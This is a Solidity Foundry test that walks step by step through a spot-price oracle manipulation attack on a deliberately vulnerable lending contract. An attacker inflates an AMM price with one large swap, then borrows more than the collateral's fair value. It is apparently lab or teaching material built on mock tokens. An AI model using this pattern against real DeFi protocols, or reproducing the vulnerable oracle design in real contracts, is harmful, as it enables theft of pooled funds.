// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test} from "forge-std/Test.sol";

import {MockWETH} from "../../src/oracle-manipulation/MockWETH.sol";
import {MockUSDC} from "../../src/oracle-manipulation/MockUSDC.sol";
import {SimpleAMM} from "../../src/oracle-manipulation/SimpleAMM.sol";
import {VulnerableLending} from "../../src/oracle-manipulation/VulnerableLending.sol";

contract OracleManipulationTest is Test {
    MockWETH internal weth;
    MockUSDC internal usdc;
    SimpleAMM internal amm;
    VulnerableLending internal lending;

    address internal attacker = makeAddr("attacker");

    uint256 internal constant INITIAL_PRICE = 2_000 ether;
    uint256 internal constant ATTACK_CAPITAL = 100_000 ether;

    function setUp() public {
        weth = new MockWETH();
        usdc = new MockUSDC();

        amm = new SimpleAMM(address(weth), address(usdc));

        // Establish the initial AMM price: 2,000 USDC per WETH.
        weth.mint(address(this), 100 ether);
        usdc.mint(address(this), 200_000 ether);

        weth.approve(address(amm), type(uint256).max);
        usdc.approve(address(amm), type(uint256).max);

        amm.addLiquidity(100 ether, 200_000 ether);

        lending = new VulnerableLending(address(amm));

        // Provide liquidity for borrowers.
        usdc.mint(address(lending), 100_000 ether);

        // Simulate temporary capital available to the attacker.
        usdc.mint(attacker, ATTACK_CAPITAL);
    }

    function test_SpotPriceManipulationAllowsOverborrowing() public {
        vm.startPrank(attacker);

        // Step 1: Buy WETH using 100,000 USDC.
        usdc.approve(address(amm), type(uint256).max);

        amm.swapUSDCForWETH(ATTACK_CAPITAL, 0);

        uint256 acquiredWETH = weth.balanceOf(attacker);

        // Step 2: Verify that the AMM spot price has increased.
        uint256 manipulatedPrice = amm.getSpotPrice();

        assertGt(manipulatedPrice, INITIAL_PRICE);

        // Step 3: Deposit all acquired WETH as collateral.
        weth.approve(address(lending), type(uint256).max);

        lending.depositCollateral(acquiredWETH);

        // Step 4: Borrow all available lending liquidity.
        lending.borrow(100_000 ether);

        vm.stopPrank();

        // Calculate collateral value using the original fair price.
        uint256 fairCollateralValue = acquiredWETH * 2_000;

        // The debt exceeds the collateral's original market value.
        assertGt(lending.debt(attacker), fairCollateralValue);

        // The attacker has recovered the 100,000 USDC spent
        // on the AMM swap through the lending protocol.
        assertEq(usdc.balanceOf(attacker), ATTACK_CAPITAL);

        // All acquired WETH is now locked as lending collateral.
        assertEq(lending.collateralDeposited(attacker), acquiredWETH);
    }
}
